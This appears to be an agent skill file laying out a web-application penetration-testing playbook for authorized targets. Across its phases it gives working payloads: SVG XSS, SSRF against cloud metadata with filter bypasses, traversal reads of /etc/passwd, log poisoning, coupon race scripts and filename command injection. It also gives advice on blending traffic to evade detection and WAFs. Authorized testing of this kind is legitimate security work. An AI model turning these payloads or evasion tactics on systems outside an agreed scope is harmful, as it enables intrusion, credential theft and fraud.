---
name: s3x-web-app-assault
description: Manual web application assault — auth surface and session handling, access-control and IDOR hunting, upload and parser abuse, SSRF, traversal and LFI, business logic, race conditions, second-order sinks. Use when actively testing an authorized web target past the landing page. Skip pure APIs and pure network services.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [web, pentest, idor, ssrf, upload, business-logic, race-condition, opsec]
---

# ⚔️ Web Application Assault

> Depth beats breadth. One working IDOR in the right object is worth 300 `/admin` 403s.

## When to use

- `s3x-stealth-recon` produced a bucketed host list and the scope covers it.
- You have accounts at multiple privilege levels (or can self-register).

Split out: raw payload craft → `s3x-injection-mastery`; client-side →
`s3x-client-side-exploitation`; API/GraphQL → `s3x-api-graphql-abuse`; smuggling
and cache → `s3x-http-desync-cache`.

## Preconditions

A browser with a proxy and a **session recorder** (Burp/Caido project per host),
plus one low-priv account. Walk the app as a user first, in browser order, and
let the proxy record everything. Do not start fuzzing before the map exists.

```bash
# keep every host's traffic in its own project, name it by bucket from recon
caido --project "acme-auth-portal"   # or burp; either way: one project per host
```

## Phase 1 — Cartography while behaving like a user

Complete every onboarding flow: register, verify email, invite a teammate, create
and share an object, upgrade/downgrade, delete. Watch for:

- parameters that look like identifiers (`id`, `uuid`, `ref`, `org_id`, `tenant`)
- hidden or disabled fields (`role`, `is_admin`, `price`, `credits`)
- client-side enforcement of anything (`disabled`, `readonly`, JS validation)
- endpoints the UI never calls but the JS bundle references (already collected in
  recon)
- state machines: what statuses exist, which transitions the UI forbids

## Phase 2 — Access control (highest yield, lowest noise)

### Horizontal

For every object ID: substitute a *second account's* ID, then a *random* ID.

```bash
# authenticated request, two identities, one endpoint
curl -s -b a.jar "https://$T/api/invoices/$ID_A" | jq .owner
curl -s -b b.jar "https://$T/api/invoices/$ID_A" | jq .owner   # same data = IDOR
```

Test *every verb* on the object, not just GET: `PATCH`, `DELETE`, and the bulk
variant (`/api/invoices/bulk` with a foreign ID inside the array). Then test the
same object through a different representation: export endpoints, PDF renderers,
`?format=csv`, mobile API version (`/v1/` vs `/v2/`), GraphQL node lookup.

### Vertical

- Method swap: `POST /admin/users` → does `GET`/`PUT` still check the role?
- Path swap: `/api/admin/...` vs `/api/...`, `/admin` vs `/Admin` vs `/admin/`
  (case and slash normalisation differ per framework)
- Header swap: `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-For: 127.0.0.1`
- Role param: append `?role=admin`, `{"role":"admin"}` on update calls
- Forced browsing against the *authenticated* app (not just anonymous): 403 vs
  redirect-to-login tells you whether the route exists

### ID shape intelligence

`1` (enumerable, sequential) is the easy case. For UUIDv1 and ULID: time-ordered,
so a leaked pair constrains the space. For UUIDv4: harvest more IDs before
concluding it is safe — one list endpoint often hands you thousands.

## Phase 3 — File upload and parser abuse

Ask: what consumes this file? If an image, does it get re-encoded? If a CSV, is
it parsed into a preview table (CSV injection)? If SVG, is it rendered inline?

```bash
# extension/MIME matrix, same bytes, different labels
printf '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>' > p.svg
for n in p.svg p.svg.png p.png p.svgz; do
  curl -s -b a.jar -F "file=@$n;type=image/svg+xml" "https://$T/api/avatar" -o /dev/null -w "$n %{http_code}\n"
done
```

Checks, in order: stored path predictability → is it served from the app origin
(XSS) or a CDN (stored-XSS via SVG only if inline) → filename traversal
(`../../x.svg`) → double extension (`x.php.jpg`) → content-type trust
(`image/png` with PHP body) → zip/archive handling (zip-slip, decompression bomb)
→ image libraries (ImageMagick `-define`, `MVG`, Ghostscript) → XXE in
`docx`/`xlsx`/`svg` when parsed server-side.

Grab the storage URL pattern and test `?download=` style endpoints for traversal
afterwards.

## Phase 4 — SSRF (with an escape plan)

```bash
# baseline: does the server fetch a URL you supply?
curl -s -b a.jar "https://$T/api/preview?url=http://<collab>/x" ; # hit in collaborator?
```

Target order: `127.0.0.1:<port>` → cloud metadata (`169.254.169.254`,
`metadata.google.internal`, `169.254.170.2` for ECS, `100.100.100.200` for
Aliyun) → internal RFC1918 sweep by port → `file://`, `gopher://`, `dict://` →
DNS-only egress checks (blind, via a unique subdomain).

Bypass ladder: decimal/octal/hex IP (`2130706433`, `0177.0.0.1`, `0x7f.1`),
`127.1`, `[::1]`, `localtest.me`, redirect chains on your own host, `@` tricks
(`http://expected.com@attacker/`), URL parser confusion (`//`, `\`, `%09`),
allowlist suffix confusion. Confirm blind SSRF by time delay / DNS hit, and only
claim impact when you get a response body or a metadata credential.

## Phase 5 — Traversal, LFI, template and file reads

```bash
curl -s "https://$T/download?f=../../../../etc/passwd"
curl -s "https://$T/download?f=....//....//....//etc/passwd"     # filter strips ../
curl -s "https://$T/download?f=/etc/passwd%00.png"                # null truncation, legacy
curl -s "https://$T/static/..;/..;/WEB-INF/web.xml"               # path normalisation
```

Wrappers and reads that matter: `php://filter/convert.base64-encode/resource=`
(for source disclosure), `expect://`, `zip://`, `/proc/self/environ`,
`/proc/self/cwd/`, log poisoning (`/var/log/nginx/access.log` after a UA-payload
request), `/proc/self/fd/*` for open handles. On Windows: `C:\Windows\win.ini`,
`\\?\C:\`, 8.3 short names.

## Phase 6 — Business logic and races

Map every rule the app states in copy ("only 1 coupon", "48h window", "max 5
seats") and invert it: negative quantities, zero, floats (`0.00001`), overflow,
currency confusion, coupon stacking, coupon reuse after refund, invite-to-self,
self-approval, downgrade-then-keep-entitlements, timezone edge on expiry.

### Race conditions (single-packet attack)

HTTP/2 makes true simultaneity possible; last-byte sync still works on HTTP/1.1.

```bash
# Burp: Turbo Intruder with engine=HTTP2, single-packet attack
# CLI equivalent: 20 parallel redemptions of the same one-time coupon
seq 20 | xargs -P20 -I{} curl -s -b a.jar -X POST "https://$T/api/coupon/redeem" \
  -H 'content-type: application/json' -d '{"code":"ONCE"}' -w "%{http_code}\n" | sort | uniq -c
```

Prove it by counting succeeded effects server-side, not by request status.

## Phase 7 — Second order and stored paths

Everything you stored earlier (name, avatar, comment, filename, header) is
re-consumed somewhere: admin panel, PDF generator, CSV export, email template,
search index. Re-visit each sink with a payload that only fires *there*
(`$(id)` in a filename rendered by a shell, `<svg onload>` in a name rendered in
the admin list, `{{7*7}}` in a subject line).

## Telemetry map

| Technique | Artifact | Blending |
|-----------|----------|----------|
| Forced browsing | 403/404 burst in access log | tier-one wordlist, real UA |
| IDOR sweep | many 200s on one path, same session | 5-10 rps, sequential IDs with gaps |
| Upload tests | multipart POSTs, distinct sizes | one test file per class, delete after |
| SSRF | outbound from app IP | few requests, unique canary host |
| Race | burst on one endpoint | 20 max, off-peak |
| Payload injection | WAF hits, 500s | encode per `s3x-injection-mastery` |

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| WAF 403 on `?` payloads | signature match | encode, reorder params, use JSON body |
| Every object 403 for user B | global ACL, not per-object | check the session, then try ID from *same* tenant |
| Upload succeeds, file inert | served with `Content-Disposition` | try SVG inline, then HTML polyglot |
| SSRF only returns timing | no response body passthrough | use DNS + port state, escalate to gopher later |
| Race never wins | requests serialised upstream | HTTP/2 single-packet, or move to a lower-latency egress |

## Checklist

- [ ] Full user journey recorded, every endpoint catalogued
- [ ] Access control tested per verb, per representation, per version
- [ ] Upload matrix run and storage path characterised
- [ ] SSRF ladder completed incl. metadata
- [ ] Traversal tested with normalisation bypasses
- [ ] Business rules inverted systematically
- [ ] Second-order sinks re-tested with stored payloads
- [ ] Each finding has request/response pair + impact statement

## Handoff

→ `s3x-injection-mastery` (once a parameter is confirmed parse-influenced),
`s3x-auth-token-bypass` (session/JWT weaknesses), `s3x-covert-exfil` (data pull
from a proven read), `s3x-report-deliverable` at objective completion.
